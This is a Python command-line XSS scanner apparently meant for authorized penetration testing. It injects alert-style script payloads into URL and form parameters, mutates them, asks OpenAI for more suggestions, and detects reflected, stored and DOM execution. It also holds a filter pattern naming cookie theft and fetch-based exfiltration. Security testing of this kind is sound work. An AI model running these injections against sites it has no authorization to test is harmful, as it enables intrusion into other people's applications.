#!/usr/bin/env python3
"""

Features:
 - Pre-check (marker reflection) non-destructive
 - Reflected / Stored / DOM XSS detection
 - AI-assisted payload suggestions (OpenAI or local stub)
 - Payload mutation engine (encodings, double-encode, event-based)
 - Context classifier (attribute/script/text/comment)
 - Async HTTP scanning (aiohttp) + concurrent Playwright DOM checks
 - Reporting: JSON + simple HTML
 - Legal safeguards: --agree-terms and --coa-file required
 - Playwright setup helper
Author:
"""
import argparse
import asyncio
import aiohttp
import time
import json
import os
import sys
import logging
import secrets
import html
import base64
import re
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse, quote_plus
from concurrent.futures import ThreadPoolExecutor
from typing import List, Dict, Any, Optional
from bs4 import BeautifulSoup

import sys


_have_playwright = False
try:
    from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout
    _have_playwright = True
except Exception:
    pass

_try_openai = False
try:
    import openai
    _try_openai = True
except Exception:
    pass

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")

# ------------------------
# Helper / install helpers
# ------------------------
def ensure_playwright():
    """Try to install playwright if missing (best-effort)."""
    global _have_playwright
    if _have_playwright:
        return True
    logging.info("Playwright not found — attempting to install (requires network & pip).")
    rc = os.system("pip install playwright")
    if rc != 0:
        logging.warning("pip install playwright failed. Please install manually: pip install playwright")
        return False
    rc = os.system("playwright install chromium")
    if rc != 0:
        logging.warning("playwright install chromium failed. Run: playwright install chromium")
        return False
    # re-import
    try:
        from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout  # noqa
        _have_playwright = True
        return True
    except Exception:
        logging.warning("Failed to import playwright after installation.")
        return False

# ------------------------
# CLI
# ------------------------
def parse_args():
    p = argparse.ArgumentParser(prog="xssai", description="XSS-AI CLI (authorized pentesting only)")
    p.add_argument("-u", "--url", required=True, help="Target URL")
    p.add_argument("-p", "--param", action="append", help="Parameter to test (repeatable)")
    p.add_argument("--method", choices=["GET","POST"], default="GET")
    p.add_argument("--data", help="POST data (form-encoded or JSON)")
    p.add_argument("-P", "--payload", action="append", help="Custom payload (repeatable)")
    p.add_argument("--payload-file", help="Payload file (one payload per line)")
    p.add_argument("--ai-model", choices=["none","openai","local"], default="none", help="AI payload generator")
    p.add_argument("--openai-key-env", default="OPENAI_API_KEY", help="Env var name for OpenAI API key")
    p.add_argument("--auto", action="store_true", help="Auto-run scan even if marker precheck negative")
    p.add_argument("--threads", type=int, default=16, help="Concurrent HTTP tasks")
    p.add_argument("--rate", type=float, default=10.0, help="Max requests per second per worker (approx)")
    p.add_argument("--dom", action="store_true", help="Enable DOM checks (Playwright required)")
    p.add_argument("--out", default="xss_report.json", help="Output JSON file")
    p.add_argument("--html-out", default="xss_report.html", help="Output HTML report")
    p.add_argument("--timeout", type=int, default=10)
    p.add_argument("--agree-terms", action="store_true", help="Confirm you have authorization to test")
    p.add_argument("--coa-file", help="Path to Certificate of Authorization (file)")
    p.add_argument("--max-tests", type=int, default=2000, help="Hard cap on number of injection tests")
    return p.parse_args()

# ------------------------
# Network utils (async)
# ------------------------
class AsyncRateLimiter:
    def __init__(self, rps: float):
        self.delay = 1.0 / rps if rps and rps > 0 else 0.0
        self._lock = asyncio.Lock()
        self._last = 0.0

    async def wait(self):
        if self.delay <= 0:
            return
        async with self._lock:
            now = time.time()
            diff = self._last + self.delay - now
            if diff > 0:
                await asyncio.sleep(diff)
            self._last = time.time()

async def async_get(session: aiohttp.ClientSession, url: str, timeout: int):
    try:
        async with session.get(url, timeout=timeout) as r:
            text = await r.text(errors='ignore')
            return r.status, str(r.url), text
    except Exception as e:
        return None, None, None

async def async_post(session: aiohttp.ClientSession, url: str, data: Optional[str], timeout: int):
    try:
        headers = {"Content-Type":"application/x-www-form-urlencoded"}
        # If looks like JSON, set json
        if data and (data.strip().startswith("{") or data.strip().startswith("[")):
            async with session.post(url, json=json.loads(data), timeout=timeout) as r:
                text = await r.text(errors='ignore')
                return r.status, str(r.url), text
        else:
            async with session.post(url, headers=headers, data=data, timeout=timeout) as r:
                text = await r.text(errors='ignore')
                return r.status, str(r.url), text
    except Exception as e:
        return None, None, None

# ------------------------
# Payload engine
# ------------------------
def load_payloads_from_args(args) -> List[str]:
    payloads = []
    if args.payload:
        payloads += args.payload
    if args.payload_file:
        if os.path.isfile(args.payload_file):
            with open(args.payload_file, "r", encoding="utf-8") as f:
                for line in f:
                    line=line.strip()
                    if line:
                        payloads.append(line)
    # default safe alert payloads if none provided
    if not payloads:
        payloads = [
            "<script>alert(1)</script>",
            "\"><svg/onload=alert(1)>",
            "<img src=x onerror=alert(1)>"
        ]
    # dedup preserve order
    seen=set(); out=[]
    for p in payloads:
        if p not in seen:
            seen.add(p); out.append(p)
    return out

def mutate_payloads(payloads: List[str]) -> List[str]:
    out=[]
    for p in payloads:
        out.append(p)
        out.append(html.escape(p))                 # HTML-escaped
        out.append(quote_plus(p))                 # URL-encoded
        out.append(p.replace('<','%3C').replace('>','%3E'))  # percent-encoded
        # base64 injection as example (not executed by browsers, useful for filter tests)
        out.append(base64.b64encode(p.encode()).decode())
        # small event-based variations
        if "alert" in p:
            out.append(p.replace("alert", "console.log"))
    # dedup
    res=[]
    for x in out:
        if x not in res:
            res.append(x)
    return res

# ------------------------
# AI Payload Generation (example)
# ------------------------
def ai_generate_payloads_openai(context_html: str, api_key: str, limit: int=5) -> List[str]:
    """Example OpenAI integration — uses environment-provided key string.
       IMPORTANT: do not send sensitive HTML with secrets to cloud APIs unless allowed."""
    if not _try_openai:
        logging.warning("openai library not available; skipping OpenAI AI generation.")
        return []
    if not api_key:
        logging.warning("OpenAI key missing (env var). Skipping AI generation.")
        return []
    # very simple redaction: remove values of input fields that look sensitive
    redacted = re.sub(r'(value\\s*=\\s*")[^"]+"', r'\\1[REDACTED]"', context_html, flags=re.IGNORECASE)
    prompt = (
        "You are a security assistant. Given the (redacted) HTML/JS context below, "
        "suggest up to {} non-destructive XSS test payloads. Each one-line payload should be a single payload string. "
        "Do not suggest payloads that exfiltrate data to external domains. Use harmless alert/console payloads only.\n\n"
        "HTML/JS CONTEXT (REDACTED):\n{}\n\nRespond with one payload per line."
    ).format(limit, redacted[:6000])
    openai.api_key = api_key
    try:
        resp = openai.ChatCompletion.create(
            model="gpt-4o-mini",
            messages=[{"role":"user","content":prompt}],
            max_tokens=400,
            temperature=0.2
        )
        txt = resp.choices[0].message['content'] if 'message' in resp.choices[0] else resp.choices[0].text
        # split lines and sanitize
        lines = [l.strip() for l in txt.splitlines() if l.strip()]
        cleaned=[]
        for l in lines:
            # remove obvious exfiltration patterns
            if "fetch(" in l or "XMLHttpRequest" in l or "document.cookie" in l.lower():
                continue
            cleaned.append(l)
        return cleaned[:limit]
    except Exception as e:
        logging.warning("OpenAI request failed: %s", e)
        return []

def ai_generate_payloads_local_stub(context_html: str, limit: int=5) -> List[str]:
    # Local heuristic-based suggestions
    suggestions = [
        "<svg/onload=alert(1)>",
        "<img src=x onerror=alert(1)>",
        "\"><script>alert(1)</script>"
    ]
    return suggestions[:limit]

# ------------------------
# Context classifier
# ------------------------
def classify_reflection_context(html_snippet: str, payload: str) -> str:
    """Return one of ['script','attribute','comment','text','unknown']"""
    try:
        s = html_snippet.lower()
        if "<script" in s:
            return "script"
        if "<!--" in s and "-->" in s:
            return "comment"
        # attribute presence heuristic: look for = "payload" or ='payload' or attribute without quotes
        attr_re = re.compile(r'\\w+\\s*=\\s*["\\\']?'+re.escape(payload.lower())+'["\\\']?', re.IGNORECASE)
        if attr_re.search(s):
            return "attribute"
        return "text"
    except Exception:
        return "unknown"

# ------------------------
# Marker pre-check (non-destructive)
# ------------------------
async def marker_reflection_check(session: aiohttp.ClientSession, base_url: str, params: List[str], method: str, data: Optional[str], rlim: AsyncRateLimiter, timeout: int):
    findings = {}
    for p in params:
        token = "__XSSAI_MARKER_{}__".format(secrets.token_hex(6))
        if method == "GET":
            # inject
            parsed = urlparse(base_url)
            qs = dict(parse_qsl(parsed.query, keep_blank_values=True))
            qs[p] = token
            new_q = urlencode(qs, doseq=True)
            test_url = parsed._replace(query=new_q).geturl()
            await rlim.wait()
            status, final_url, body = await async_get(session, test_url, timeout)
        else:
            # POST: try JSON or form
            post = data or ""
            try:
                jd = json.loads(post) if post else {}
                if isinstance(jd, dict):
                    jd[p] = token
                    await rlim.wait()
                    status, final_url, body = await async_post(session, base_url, json.dumps(jd), timeout)
                else:
                    kv = dict(parse_qsl(post or ""))
                    kv[p] = token
                    await rlim.wait()
                    status, final_url, body = await async_post(session, base_url, urlencode(kv), timeout)
            except Exception:
                kv = dict(parse_qsl(post or ""))
                kv[p] = token
                await rlim.wait()
                status, final_url, body = await async_post(session, base_url, urlencode(kv), timeout)
        if body and token in body:
            snippet = body[max(0, body.find(token)-120): body.find(token)+len(token)+120]
            findings[p] = {"reflected": True, "snippet": snippet, "url": final_url, "status": status}
        else:
            findings[p] = {"reflected": False}
    return findings

# ------------------------
# DOM check via Playwright (run in thread to keep asyncio loop free)
# ------------------------
def dom_check_playwright(url: str, param: str, payload: str, timeout: int=8) -> Dict[str,Any]:
    if not _have_playwright:
        return {"executed": False, "reason": "playwright_missing"}
    try:
        with sync_playwright() as pw:
            browser = pw.chromium.launch(headless=True)
            context = browser.new_context()
            page = context.new_page()
            executed = False
            def on_dialog(dialog):
                nonlocal executed
                executed = True
                try:
                    dialog.dismiss()
                except:
                    pass
            page.on("dialog", on_dialog)
            # build test url (GET)
            parsed = urlparse(url)
            qs = dict(parse_qsl(parsed.query, keep_blank_values=True))
            qs[param] = payload
            new = parsed._replace(query=urlencode(qs, doseq=True)).geturl()
            try:
                page.goto(new, timeout=timeout*1000)
                page.wait_for_timeout(1000)
            except Exception:
                pass
            context.close()
            browser.close()
            return {"executed": executed}
    except Exception as e:
        return {"executed": False, "reason": str(e)}

# ------------------------
# Stored XSS heuristic
# ------------------------
async def stored_xss_heuristic(session: aiohttp.ClientSession, base_url: str, param: str, payload: str, method: str, data: Optional[str], rlim: AsyncRateLimiter, timeout: int):
    # 1) submit payload
    if method == "GET":
        parsed = urlparse(base_url)
        qs = dict(parse_qsl(parsed.query, keep_blank_values=True))
        qs[param] = payload
        submit_url = parsed._replace(query=urlencode(qs, doseq=True)).geturl()
        await rlim.wait()
        status, final, body = await async_get(session, submit_url, timeout)
    else:
        post = data or ""
        try:
            jd = json.loads(post) if post else {}
            if isinstance(jd, dict):
                jd[param] = payload
                await rlim.wait()
                status, final, body = await async_post(session, base_url, json.dumps(jd), timeout)
            else:
                kv = dict(parse_qsl(post or ""))
                kv[param] = payload
                await rlim.wait()
                status, final, body = await async_post(session, base_url, urlencode(kv), timeout)
        except Exception:
            kv = dict(parse_qsl(post or ""))
            kv[param] = payload
            await rlim.wait()
            status, final, body = await async_post(session, base_url, urlencode(kv), timeout)
    # 2) probe (heuristic: re-get homepage or returned URL)
    probe_url = final or base_url
    await rlim.wait()
    status2, final2, body2 = await async_get(session, probe_url, timeout)
    if body2 and payload in body2:
        snippet = body2[max(0, body2.find(payload)-120): body2.find(payload)+len(payload)+120]
        return {"stored": True, "snippet": snippet, "url": final2}
    return {"stored": False}

# ------------------------
# Runner
# ------------------------
async def run_scan(args):
    # authorization checks
    if not args.agree_terms:
        logging.error("Must pass --agree-terms (you confirm authorization). Exiting.")
        sys.exit(1)
    if not args.coa_file or not os.path.isfile(args.coa_file):
        logging.error("Must provide --coa-file pointing to a valid file (COA). Exiting.")
        sys.exit(1)

    # prepare payloads
    base_payloads = load_payloads_from_args(args)
    logging.info("Base payloads: %d items", len(base_payloads))

    # optional AI gen
    ai_payloads=[]
    if args.ai_model == "openai":
        key = os.getenv(args.openai_key_env)
        if key:
            # fetch target HTML safely redacted
            async with aiohttp.ClientSession() as s:
                await asyncio.sleep(0)  # yield
                _,_,html_text = await async_get(s, args.url, args.timeout)
            ai_payloads = ai_generate_payloads_openai(html_text or "", key, limit=6)
        else:
            logging.warning("OpenAI model requested but env var %s not set. Skipping.", args.openai_key_env)
    elif args.ai_model == "local":
        # local heuristic suggestions
        ai_payloads = ai_generate_payloads_local_stub("", limit=4)
    if ai_payloads:
        logging.info("AI provided %d payload suggestions.", len(ai_payloads))

    merged = base_payloads + [p for p in ai_payloads if p not in base_payloads]
    final_payloads = mutate_payloads(merged)
    logging.info("Final payload set after mutation: %d items", len(final_payloads))

    # prepare params
    params = []
    if args.param:
        params = args.param
    else:
        parsed = urlparse(args.url)
        params = list(dict(parse_qsl(parsed.query, keep_blank_values=True)).keys())
    if not params:
        params = ["q"]
    logging.info("Parameters to consider: %s", params)

    # create session & rate limiter
    rlim = AsyncRateLimiter(args.rate)
    connector = aiohttp.TCPConnector(limit_per_host=args.threads)
    timeout = aiohttp.ClientTimeout(total=args.timeout + 5)
    results = []
    total_tests = 0
    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        # Step 1: pre-check markers
        logging.info("Starting marker pre-check (non-destructive)...")
        precheck = await marker_reflection_check(session, args.url, params, args.method, args.data, rlim, args.timeout)
        logging.info("Precheck done. Reflected params: %s", [p for p,i in precheck.items() if i.get("reflected")])

        # decide which params to actively test
        params_to_test = [p for p,i in precheck.items() if i.get("reflected")]
        if args.auto and not params_to_test:
            params_to_test = params
            logging.info("--auto set and no reflected markers found; testing all params.")

        if not params_to_test:
            logging.warning("No params to test (marker pre-check negative). Exiting with precheck report.")
            out = {"target": args.url, "precheck": precheck, "ai_suggestions": ai_payloads, "tests_run": 0}
            with open(args.out, "w", encoding="utf-8") as f:
                json.dump(out, f, indent=2, ensure_ascii=False)
            return out

        # Step 2: run async tests (reflected checks + stored heuristics) and schedule DOM checks in threadpool
        loop = asyncio.get_event_loop()
        executor = ThreadPoolExecutor(max_workers=4)
        tasks = []
        for p in params_to_test:
            for pl in final_payloads:
                if total_tests >= args.max_tests:
                    break
                total_tests += 1
                tasks.append((p, pl))
            if total_tests >= args.max_tests:
                break

        sem = asyncio.Semaphore(args.threads)

        async def worker(param, payload):
            async with sem:
                record = {"param": param, "payload": payload, "reflected": False, "dom": False, "stored": False}
                # http injection
                if args.method == "GET":
                    parsed = urlparse(args.url)
                    qs = dict(parse_qsl(parsed.query, keep_blank_values=True))
                    qs[param] = payload
                    target = parsed._replace(query=urlencode(qs, doseq=True)).geturl()
                    await rlim.wait()
                    status, final, body = await async_get(session, target, args.timeout)
                else:
                    # POST handling
                    post = args.data or ""
                    try:
                        jd = json.loads(post) if post else {}
                        if isinstance(jd, dict):
                            jd[param] = payload
                            await rlim.wait()
                            status, final, body = await async_post(session, args.url, json.dumps(jd), args.timeout)
                        else:
                            kv = dict(parse_qsl(post or ""))
                            kv[param] = payload
                            await rlim.wait()
                            status, final, body = await async_post(session, args.url, urlencode(kv), args.timeout)
                    except Exception:
                        kv = dict(parse_qsl(post or ""))
                        kv[param] = payload
                        await rlim.wait()
                        status, final, body = await async_post(session, args.url, urlencode(kv), args.timeout)

                if body and payload in body:
                    record["reflected"] = True
                    record["snippet"] = body[max(0, body.find(payload)-120): body.find(payload)+len(payload)+120]
                    record["context"] = classify_reflection_context(record["snippet"], payload)

                # schedule DOM (if requested and available)
                if args.dom:
                    if not _have_playwright:
                        # try to auto-install once
                        ok = ensure_playwright()
                        if not ok:
                            record["dom_error"] = "playwright unavailable"
                        else:
                            # refresh _have_playwright import - simple re-import attempt
                            try:
                                from playwright.sync_api import sync_playwright  # noqa
                                record["dom_note"] = "playwright available"
                            except Exception:
                                record["dom_error"] = "playwright import failed after install"
                    if _have_playwright:
                        try:
                            future = loop.run_in_executor(executor, dom_check_playwright, args.url, param, payload, args.timeout)
                            domres = await future
                            record["dom"] = bool(domres.get("executed", False))
                            if domres.get("reason"):
                                record.setdefault("dom_meta", domres.get("reason"))
                        except Exception as e:
                            record["dom_error"] = str(e)

                # stored heuristic if auto
                if args.auto:
                    stored_res = await stored_xss_heuristic(session, args.url, param, payload, args.method, args.data, rlim, args.timeout)
                    if stored_res.get("stored"):
                        record["stored"] = True
                        record["stored_snippet"] = stored_res.get("snippet")

                return record

        # run workers with concurrency
        coros = [worker(p, pl) for p,pl in tasks]
        logging.info("Launching %d async tests (concurrent workers=%d).", len(coros), args.threads)
        # chunking to avoid insane memory
        results = []
        BATCH = 200
        for i in range(0, len(coros), BATCH):
            batch = coros[i:i+BATCH]
            batch_res = await asyncio.gather(*batch, return_exceptions=True)
            for r in batch_res:
                if isinstance(r, Exception):
                    logging.debug("Worker exception: %s", r)
                else:
                    results.append(r)

    # Summarize
    findings = [r for r in results if r.get("reflected") or r.get("dom") or r.get("stored")]
    report = {
        "target": args.url,
        "params_tested": params_to_test,
        "precheck": precheck,
        "num_tests_executed": len(results),
        "num_findings": len(findings),
        "findings": findings,
        "notes": "Authorized testing only. Keep COA on file."
    }

    # Save JSON
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(report, f, indent=2, ensure_ascii=False)

    # Save HTML simple report
    try:
        html_parts = ["<html><head><meta charset='utf-8'><title>XSSAI Report</title></head><body>"]
        html_parts.append(f"<h1>Scan report for {args.url}</h1>")
        html_parts.append(f"<p>Findings: {len(findings)} / Tests: {len(results)}</p>")
        for idx, r in enumerate(findings, 1):
            html_parts.append("<hr/>")
            html_parts.append(f"<h2>Finding #{idx}</h2>")
            html_parts.append(f"<pre>param: {html.escape(str(r.get('param')))}\\npayload: {html.escape(str(r.get('payload')))}\\ncontext: {html.escape(str(r.get('context', '')))}</pre>")
            if r.get("snippet"):
                html_parts.append("<details><summary>Evidence snippet</summary><pre>"+html.escape(r.get("snippet"))+"</pre></details>")
            if r.get("dom"):
                html_parts.append("<p><strong>DOM executed</strong></p>")
            if r.get("stored"):
                html_parts.append("<p><strong>Stored</strong></p>")
        html_parts.append("</body></html>")
        with open(args.html_out, "w", encoding="utf-8") as hf:
            hf.write("\n".join(html_parts))
    except Exception as e:
        logging.warning("Failed to write HTML report: %s", e)

    logging.info("Scan finished: %d findings. JSON report: %s, HTML report: %s", len(findings), args.out, args.html_out)
    return report

# ------------------------
# Entry
# ------------------------
def main():
    args = parse_args()
    try:
        loop = asyncio.get_event_loop()
    except RuntimeError:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
    result = loop.run_until_complete(run_scan(args))
    # print summary
    print(json.dumps({"target": args.url, "findings": result.get("num_findings")}, indent=2))

if __name__ == "__main__":
    main()
